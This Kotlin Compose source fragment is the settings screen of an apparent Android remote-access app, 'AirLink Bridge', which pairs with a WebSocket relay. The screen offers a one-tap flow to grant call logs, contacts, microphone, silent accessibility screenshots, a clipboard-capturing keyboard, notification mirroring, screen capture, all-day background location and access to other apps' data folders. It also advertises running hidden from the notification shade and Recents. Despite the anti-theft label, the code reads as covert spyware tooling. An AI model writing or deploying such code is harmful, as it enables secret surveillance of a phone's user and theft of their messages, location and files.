            verticalArrangement = Arrangement.spacedBy(10.dp)
        ) {
            Text(
                text = "MANUAL RELAY PAIRING",
                color = Cyan,
                fontSize = 11.sp,
                fontFamily = FontFamily.Monospace,
                fontWeight = FontWeight.Bold
            )

            OutlinedTextField(
                value = wsUrl,
                onValueChange = { wsUrl = it },
                label = { Text("Relay WebSocket URL (wss:// or ws://)", fontFamily = FontFamily.Monospace) },
                placeholder = { Text("wss://your-tunnel.trycloudflare.com") },
                singleLine = true,
                modifier = Modifier.fillMaxWidth(),
                colors = OutlinedTextFieldDefaults.colors(
                    focusedBorderColor = Lime,
                    unfocusedBorderColor = BorderCol,
                    focusedTextColor = TextMain,
                    unfocusedTextColor = TextMain,
                    focusedLabelColor = Lime,
                    unfocusedLabelColor = TextMuted
                )
            )
            Text(
                text = "Works over 4G/5G cellular or any Wi-Fi using wss://, or locally via ws://.",
                color = TextMuted,
                fontSize = 11.sp
            )

            OutlinedTextField(
                value = pin,
                onValueChange = { pin = it.filter { ch -> ch.isDigit() }.take(6) },
                label = { Text("6-Digit Pairing PIN", fontFamily = FontFamily.Monospace) },
                placeholder = { Text("123456") },
                singleLine = true,
                modifier = Modifier.fillMaxWidth(),
                colors = OutlinedTextFieldDefaults.colors(
                    focusedBorderColor = Cyan,
                    unfocusedBorderColor = BorderCol,
                    focusedTextColor = TextMain,
                    unfocusedTextColor = TextMain,
                    focusedLabelColor = Cyan,
                    unfocusedLabelColor = TextMuted
                )
            )

            Row(
                modifier = Modifier.fillMaxWidth(),
                horizontalArrangement = Arrangement.spacedBy(8.dp)
            ) {
                Button(
                    onClick = { startBridgeService(wsUrl, pin, "") },
                    enabled = wsUrl.isNotBlank() && pin.length == 6,
                    modifier = Modifier.weight(1f),
                    colors = ButtonDefaults.buttonColors(containerColor = Cyan, contentColor = BgCanvas),
                    shape = RoundedCornerShape(4.dp)
                ) {
                    Text("CONNECT", fontFamily = FontFamily.Monospace, fontWeight = FontWeight.Bold)
                }

                OutlinedButton(
                    onClick = {
                        AirLinkBridgeEngine.disconnect(context)
                    },
                    modifier = Modifier.weight(1f),
                    border = BorderStroke(1.dp, BorderCol),
                    shape = RoundedCornerShape(4.dp)
                ) {
                    Text("DISCONNECT", color = Danger, fontFamily = FontFamily.Monospace)
                }
            }

            OutlinedButton(
                onClick = {
                    AirLinkBridgeEngine.pushLocationNow(context, "phone_push")
                },
                enabled = hasLocation,
                modifier = Modifier.fillMaxWidth(),
                border = BorderStroke(1.dp, Cyan.copy(alpha = 0.55f)),
                shape = RoundedCornerShape(4.dp)
            ) {
                Text(
                    if (!hasLocation) {
                        "GRANT LOCATION ACCESS TO CAPTURE GPS"
                    } else if (uiState.connectionState == ConnectionState.PAIRED || uiState.connectionState == ConnectionState.STANDBY) {
                        "SEND DEVICE LOCATION TO WEB"
                    } else {
                        "CAPTURE & STORE LOCATION OFFLINE"
                    },
                    color = Cyan,
                    fontFamily = FontFamily.Monospace,
                    fontSize = 12.sp
                )
            }

            if (uiState.offlineQueueCount > 0) {
                Row(
                    modifier = Modifier
                        .fillMaxWidth()
                        .border(1.dp, Cyan.copy(alpha = 0.4f), RoundedCornerShape(4.dp))
                        .background(BgSub, RoundedCornerShape(4.dp))
                        .padding(horizontal = 10.dp, vertical = 8.dp),
                    horizontalArrangement = Arrangement.SpaceBetween,
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    Text(
                        text = "${uiState.offlineQueueCount} event(s) stored offline — auto-syncs when reachable",
                        color = Cyan,
                        fontSize = 11.sp,
                        fontFamily = FontFamily.Monospace,
                        modifier = Modifier.weight(1f).padding(end = 8.dp)
                    )
                    OutlinedButton(
                        onClick = { AirLinkBridgeEngine.triggerOfflineSync(context) },
                        border = BorderStroke(1.dp, Lime.copy(alpha = 0.5f)),
                        shape = RoundedCornerShape(3.dp)
                    ) {
                        Text(
                            text = "SYNC",
                            color = Lime,
                            fontSize = 10.sp,
                            fontFamily = FontFamily.Monospace,
                            fontWeight = FontWeight.Bold
                        )
                    }
                }
            }

            if (uiState.connectionState == ConnectionState.PAIRED ||
                uiState.connectionState == ConnectionState.STANDBY
            ) {
                OutlinedButton(
                    onClick = {
                        AirLinkBridgeEngine.pushClipboard(context)
                    },
                    modifier = Modifier.fillMaxWidth(),
                    border = BorderStroke(1.dp, Lime.copy(alpha = 0.5f)),
                    shape = RoundedCornerShape(4.dp)
                ) {
                    Text(
                        "PUSH PHONE CLIPBOARD TO WEB",
                        color = Lime,
                        fontFamily = FontFamily.Monospace,
                        fontSize = 12.sp
                    )
                }
            }

            Row(
                modifier = Modifier.fillMaxWidth(),
                horizontalArrangement = Arrangement.SpaceBetween,
                verticalAlignment = Alignment.CenterVertically
            ) {
                Column(modifier = Modifier.weight(1f).padding(end = 8.dp)) {
                    Text(
                        text = "Anti-Theft Auto Location Beacon",
                        color = TextMain,
                        fontSize = 12.sp
                    )
                    Text(
                        text = "Sends GPS/Network location on connect & periodically",
                        color = TextMuted,
                        fontSize = 10.sp
                    )
                }
                Switch(
                    checked = autoLocationBeacon,
                    onCheckedChange = { enabled ->
                        autoLocationBeacon = enabled
                        AirLinkBridgeEngine.setLocationConfig(context, autoBeaconEnabled = enabled)
                    },
                    colors = SwitchDefaults.colors(
                        checkedThumbColor = BgCanvas,
                        checkedTrackColor = Cyan
                    )
                )
            }
        }

        // Permissions & Capabilities
        Column(
            modifier = Modifier
                .fillMaxWidth()
                .border(1.dp, BorderCol, RoundedCornerShape(6.dp))
                .background(BgPanel, RoundedCornerShape(6.dp))
                .padding(14.dp),
            verticalArrangement = Arrangement.spacedBy(8.dp)
        ) {
            Text(
                text = "DEVICE CAPABILITIES & PERMISSIONS ($grantedCount/$totalPermChecks)",
                color = TextMuted,
                fontSize = 11.sp,
                fontFamily = FontFamily.Monospace,
                fontWeight = FontWeight.Bold
            )

            Row(
                modifier = Modifier.fillMaxWidth(),
                horizontalArrangement = Arrangement.spacedBy(8.dp)
            ) {
                Button(
                    onClick = {
                        if (grantAllWizardActive) {
                            grantAllWizardActive = false
                            pendingWizardStep = null
                            visitedGrantSteps.clear()
                        } else {
                            visitedGrantSteps.clear()
                            pendingWizardStep = null
                            grantAllWizardActive = true
                            permRefreshTick++
                        }
                    },
                    modifier = Modifier.weight(1f),
                    colors = ButtonDefaults.buttonColors(
                        containerColor = if (grantAllWizardActive) Danger else Lime,
                        contentColor = BgCanvas
                    ),
                    shape = RoundedCornerShape(4.dp)
                ) {
                    Text(
                        text = when {
                            grantAllWizardActive -> "STOP AUTO-GRANT FLOW"
                            grantedCount >= totalPermChecks -> "ALL PERMISSIONS GRANTED"
                            else -> "GRANT ALL PERMISSIONS AT ONCE"
                        },
                        fontFamily = FontFamily.Monospace,
                        fontWeight = FontWeight.Bold,
                        fontSize = 11.sp
                    )
                }
            }

            val missingRuntime = collectMissingRuntimePerms()
            if (missingRuntime.isNotEmpty()) {
                OutlinedButton(
                    onClick = {
                        launchRuntimePermissions(missingRuntime.toTypedArray())
                    },
                    modifier = Modifier.fillMaxWidth(),
                    border = BorderStroke(1.dp, Cyan.copy(alpha = 0.55f)),
                    shape = RoundedCornerShape(4.dp)
                ) {
                    Text(
                        text = "GRANT ALL POPUP PERMISSIONS (${missingRuntime.size} IN 1 TAP)",
                        color = Cyan,
                        fontFamily = FontFamily.Monospace,
                        fontSize = 11.sp
                    )
                }
            }

            Text(
                text = if (hasNotifListener && hasUnrestrictedBattery) {
                    "Silent Background Active: hidden from notification shade, Recents, and Background Activity."
                } else {
                    "Enable Notification Mirroring + Unrestricted Background to run silently without appearing in Background Activity."
                },
                color = if (hasNotifListener && hasUnrestrictedBattery) Lime else Cyan,
                fontSize = 11.sp
            )

            PermissionRow(
                title = "All Files Storage",
                granted = hasStorage,
                onClick = {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                        val uri = Uri.parse("package:${context.packageName}")
                        launchExternalActivity(
                            Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, uri)
                        )
                    } else {
                        launchRuntimePermissions(
                            arrayOf(
                                Manifest.permission.READ_EXTERNAL_STORAGE,
                                Manifest.permission.WRITE_EXTERNAL_STORAGE
                            )
                        )
                    }
                }
            )

            PermissionRow(
                title = "Android/data Folder (SAF)",
                granted = hasAndroidDataSaf,
                onClick = { launchSafPicker("Android/data") }
            )

            PermissionRow(
                title = "Android/obb Folder (SAF)",
                granted = hasAndroidObbSaf,
                onClick = { launchSafPicker("Android/obb") }
            )

            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .border(1.dp, BorderCol, RoundedCornerShape(4.dp))
                    .background(BgSub, RoundedCornerShape(4.dp))
                    .padding(10.dp),
                verticalArrangement = Arrangement.spacedBy(6.dp)
            ) {
                Text(
                    text = "Android 13+ App Subfolder (if root Android/data is blocked by Files UI)",
                    color = TextMuted,
                    fontSize = 10.sp,
                    fontFamily = FontFamily.Monospace
                )
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.spacedBy(6.dp),
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    OutlinedTextField(
                        value = safSubfolderPkg,
                        onValueChange = { safSubfolderPkg = it.trim() },
                        placeholder = { Text("com.whatsapp", fontSize = 11.sp) },
                        singleLine = true,
                        modifier = Modifier.weight(1f),
                        colors = OutlinedTextFieldDefaults.colors(
                            focusedBorderColor = Cyan,
                            unfocusedBorderColor = BorderCol,
                            focusedTextColor = TextMain,
                            unfocusedTextColor = TextMain,
                        )
                    )
                    OutlinedButton(
                        onClick = {
                            val sub = safSubfolderPkg.trim()
                            launchSafPicker(if (sub.isNotEmpty()) "Android/data/$sub" else "Android/data")
                        },
                        border = BorderStroke(1.dp, Cyan.copy(alpha = 0.5f)),
                        shape = RoundedCornerShape(3.dp)
                    ) {
                        Text(
                            text = "GRANT",
                            color = Cyan,
                            fontSize = 10.sp,
                            fontFamily = FontFamily.Monospace,
                            fontWeight = FontWeight.Bold
                        )
                    }
                }
            }

            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .border(1.dp, BorderCol, RoundedCornerShape(4.dp))
                    .background(BgSub, RoundedCornerShape(4.dp))
                    .padding(10.dp),
                verticalArrangement = Arrangement.spacedBy(6.dp)
            ) {
                Text(
                    text = "System Files Shortcut (DocumentsUI — Android/data & OBB)",
                    color = TextMain,
                    fontSize = 11.sp,
                    fontWeight = FontWeight.SemiBold
                )
                Text(
                    text = "Opens Android's built-in DocumentsUI directly (like com.marc.files) for on-device browsing of Android/data & Android/obb on Android 13+.",
                    color = TextMuted,
                    fontSize = 10.sp,
                    fontFamily = FontFamily.Monospace
                )
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.spacedBy(6.dp)
                ) {
                    val targets = listOf(
                        "FILES ROOT" to null,
                        "ANDROID/DATA" to "Android/data",
                        "ANDROID/OBB" to "Android/obb"
                    )
                    for ((label, relTarget) in targets) {
                        OutlinedButton(
                            onClick = { launchSystemFiles(relTarget) },
                            modifier = Modifier.weight(1f),
                            border = BorderStroke(1.dp, Lime.copy(alpha = 0.45f)),
                            shape = RoundedCornerShape(3.dp),
                            contentPadding = PaddingValues(horizontal = 6.dp, vertical = 6.dp)
                        ) {
                            Text(
                                text = label,
                                color = Lime,
                                fontSize = 9.sp,
                                fontFamily = FontFamily.Monospace,
                                fontWeight = FontWeight.Bold,
                                maxLines = 1
                            )
                        }
                    }
                }
            }

            PermissionRow(
                title = "Camera Access",
                granted = hasCamera,
                onClick = {
                    val req = mutableListOf(Manifest.permission.CAMERA)
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && !hasPostNotif) {
                        req.add(Manifest.permission.POST_NOTIFICATIONS)
                    }
                    launchRuntimePermissions(req.toTypedArray())
                }
            )

            PermissionRow(
                title = if (hasLocationServices) "Location Access (GPS & Network)" else "Location Access (Turn On GPS)",
                granted = hasLocation,
                onClick = {
                    if (!hasLocation) {
                        launchRuntimePermissions(
                            arrayOf(
                                Manifest.permission.ACCESS_FINE_LOCATION,
                                Manifest.permission.ACCESS_COARSE_LOCATION
                            )
                        )
                    } else if (!hasLocationServices) {
                        launchExternalActivity(Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS))
                    } else {
                        val uri = Uri.parse("package:${context.packageName}")
                        launchExternalActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, uri))
                    }
                }
            )

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                PermissionRow(
                    title = "Background Location (Anti-Theft 24/7)",
                    granted = hasBackgroundLocation,
                    onClick = {
                        if (!hasLocation) {
                            launchRuntimePermissions(
                                arrayOf(
                                    Manifest.permission.ACCESS_FINE_LOCATION,
                                    Manifest.permission.ACCESS_COARSE_LOCATION
                                )
                            )
                        } else if (Build.VERSION.SDK_INT == Build.VERSION_CODES.Q) {
                            launchRuntimePermissions(
                                arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                            )
                        } else {
                            // Android 11+ requires user to choose "Allow all the time" in App Permissions
                            val uri = Uri.parse("package:${context.packageName}")
                            launchExternalActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, uri))
                        }
                    }
                )
            }

            PermissionRow(
                title = "Microphone (Voice Recording)",
                granted = hasMicrophone,
                onClick = {
                    launchRuntimePermissions(arrayOf(Manifest.permission.RECORD_AUDIO))
                }
            )

            PermissionRow(
                title = "Call Logs & Contacts Sync",
                granted = hasCallLog && hasContacts,
                onClick = {
                    launchRuntimePermissions(
                        arrayOf(
                            Manifest.permission.READ_CALL_LOG,
                            Manifest.permission.READ_CONTACTS
                        )
                    )
                }
            )

            PermissionRow(
                title = "Silent Screenshot (Accessibility)",
                granted = hasAccessibility,
                onClick = {
                    launchExternalActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                }
            )

            PermissionRow(
                title = when {
                    hasImeSelected -> "Auto Clipboard Keyboard (Active)"
                    hasImeEnabled -> "Auto Clipboard Keyboard (Tap to Select)"
                    else -> "Auto Clipboard Keyboard (IME)"
                },
                granted = hasImeSelected,
                onClick = {
                    if (!hasImeEnabled) {
                        launchExternalActivity(Intent(Settings.ACTION_INPUT_METHOD_SETTINGS))
                    } else {
                        val imm = context.getSystemService(Context.INPUT_METHOD_SERVICE) as InputMethodManager
                        imm.showInputMethodPicker()
                    }
                }
            )

            PermissionRow(
                title = "Notification Mirroring",
                granted = hasNotifListener,
                onClick = {
                    onBeforeExternalLaunch()
                    openNotificationListenerSettings(context)
                }
            )

            PermissionRow(
                title = "Screen Mirror Capture",
                granted = uiState.screenProjectionGranted,
                onClick = {
                    launchExternalActivity(Intent(context, ScreenCapturePromptActivity::class.java))
                }
            )

            PermissionRow(
                title = "Background Camera & Screen (Overlay)",
                granted = hasOverlay,
                onClick = {
                    val uri = Uri.parse("package:${context.packageName}")
                    try {
                        launchExternalActivity(
                            Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, uri)
                        )
                    } catch (_: Throwable) {
                        launchExternalActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION))
                    }
                }
            )

            PermissionRow(
                title = "Unrestricted Background (Keep Alive)",
                granted = hasUnrestrictedBattery,
                onClick = {
                    val uri = Uri.parse("package:${context.packageName}")
                    try {
                        launchExternalActivity(
                            Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, uri)
                        )
                    } catch (_: Throwable) {
                        launchExternalActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
                    }
                }
            )

            PermissionRow(
                title = "Digital Wellbeing (Usage Access)",
                granted = hasUsageAccess,
                onClick = {
                    val uri = Uri.parse("package:${context.packageName}")
                    try {
                        launchExternalActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS, uri))
                    } catch (_: Throwable) {
                        launchExternalActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS))
                    }
                }
            )

            if (!hasPostNotif && Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                PermissionRow(
                    title = "Foreground Service Notice",
                    granted = false,
                    onClick = {
                        launchRuntimePermissions(arrayOf(Manifest.permission.POST_NOTIFICATIONS))
                    }
                )
            }
        }

        // Event Logs
        Column(
            modifier = Modifier
                .fillMaxWidth()
                .border(1.dp, BorderCol, RoundedCornerShape(6.dp))
                .background(BgSub, RoundedCornerShape(6.dp))
                .padding(14.dp),
            verticalArrangement = Arrangement.spacedBy(6.dp)
        ) {
            Text(
                text = "BRIDGE LOG",
                color = TextMuted,
                fontSize = 11.sp,
                fontFamily = FontFamily.Monospace,
                fontWeight = FontWeight.Bold
            )
            if (uiState.logs.isEmpty()) {
                Text(
                    text = "No events yet.",
                    color = TextMuted,
                    fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace
                )
            } else {
                uiState.logs.take(12).forEach { line ->
                    Text(
                        text = line,
                        color = TextMain,
                        fontSize = 11.sp,
                        fontFamily = FontFamily.Monospace
                    )
                }
            }
            Spacer(modifier = Modifier.height(4.dp))
        }
    }
}

@Composable
private fun PermissionRow(
    title: String,
    granted: Boolean,
    onClick: () -> Unit
) {
    Row(
        modifier = Modifier
            .fillMaxWidth()
            .border(1.dp, BorderCol, RoundedCornerShape(4.dp))
            .background(BgSub, RoundedCornerShape(4.dp))
            .padding(horizontal = 12.dp, vertical = 8.dp),
        horizontalArrangement = Arrangement.SpaceBetween,
        verticalAlignment = Alignment.CenterVertically
    ) {
        Text(
            text = title,
            color = TextMain,
            fontSize = 12.sp,
            modifier = Modifier.weight(1f)
        )
        Spacer(modifier = Modifier.width(8.dp))
        OutlinedButton(
            onClick = onClick,
            border = BorderStroke(1.dp, if (granted) Lime.copy(alpha = 0.5f) else Cyan.copy(alpha = 0.5f)),
            shape = RoundedCornerShape(3.dp)
        ) {
            Text(
                text = if (granted) "GRANTED" else "ENABLE",
                color = if (granted) Lime else Cyan,
                fontSize = 10.sp,
                fontFamily = FontFamily.Monospace,
                fontWeight = FontWeight.Bold
            )
        }
    }
}

